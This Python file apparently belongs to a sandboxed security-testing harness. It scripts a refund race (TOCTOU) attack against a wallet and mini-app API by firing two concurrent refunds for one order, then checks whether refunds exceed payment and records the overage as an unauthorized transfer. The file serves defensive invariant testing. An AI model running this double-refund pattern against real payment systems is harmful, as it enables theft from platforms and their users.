"""P1 — refund race / TOCTOU playbook (executor + its oracle checks).

Self-contained plugin: the executor and the invariant checks it proves live
together and self-register. Imports contracts/proxy only — never oracle.
"""
from __future__ import annotations

import asyncio

from ..contracts import AttackPath, PolicyVerdict, ImpactItem, ImpactKind
from ..proxy import SafetyProxy
from ._registry import register_attack, register_check, register_impact


@register_attack("P1")
async def run_refund_race(proxy: SafetyProxy) -> tuple[AttackPath, dict, dict]:
    """P1 — refund race / TOCTOU: two concurrent refunds double-credit a wallet."""
    await proxy.post("/admin/reset", json={}, action="reset sandbox")
    await proxy.post("/wallet/topup", json={"amount": 100000}, action="topup wallet (setup)")
    r = await proxy.post("/miniapp/mini_acme/order", json={"amount": 50000}, action="create order (setup)")
    oid = r.json()["order_id"]

    before = (await proxy.get("/state", action="observe state (before race)")).json()
    await asyncio.gather(
        proxy.post("/wallet/refund", json={"order_id": oid}, action="refund #1 (concurrent)"),
        proxy.post("/wallet/refund", json={"order_id": oid}, action="refund #2 (concurrent)"),
        return_exceptions=True,
    )
    after = (await proxy.get("/state", action="observe state (after race)")).json()

    path = AttackPath(
        id=f"race-{oid}",
        hops=list(proxy.steps),
        boundaries_crossed=["wallet <-> mini-app gateway"],
    )
    return path, before, after


@register_check("INV-REFUND-LE-PAID")
def _check_refund_le_paid(inv_id: str, before: dict, after: dict) -> PolicyVerdict:
    bad = {
        oid: o
        for oid, o in after.get("orders", {}).items()
        if o.get("refunded_total", 0) > o.get("paid", 0)
    }
    return PolicyVerdict(
        invariant_id=inv_id,
        violated=bool(bad),
        evidence={
            "offending_orders": bad,
            "wallet_before": before.get("wallet"),
            "wallet_after": after.get("wallet"),
        },
    )


@register_check("INV-LEDGER-ZERO")
def _check_ledger_zero(inv_id: str, before: dict, after: dict) -> PolicyVerdict:
    s = sum(e.get("amount", 0) for e in after.get("ledger", []))
    return PolicyVerdict(invariant_id=inv_id, violated=(s != 0), evidence={"ledger_sum": s})


@register_impact("INV-REFUND-LE-PAID")
def _impact_refund_overage(inv_id: str, state: dict) -> list[ImpactItem]:
    # Money refunded beyond what was paid left the platform: an unauthorized transfer.
    return [
        ImpactItem(
            kind=ImpactKind.UNAUTHORIZED_TRANSFER,
            amount_vnd=o.get("refunded_total", 0) - o.get("paid", 0),
            asset_key=f"order:{oid}", invariant_id=inv_id,
            entities={"orders": [oid], "wallets": ["wallet:main"]},
            detail="refunded beyond the amount paid",
        )
        for oid, o in (state.get("orders") or {}).items()
        if o.get("refunded_total", 0) > o.get("paid", 0)
    ]
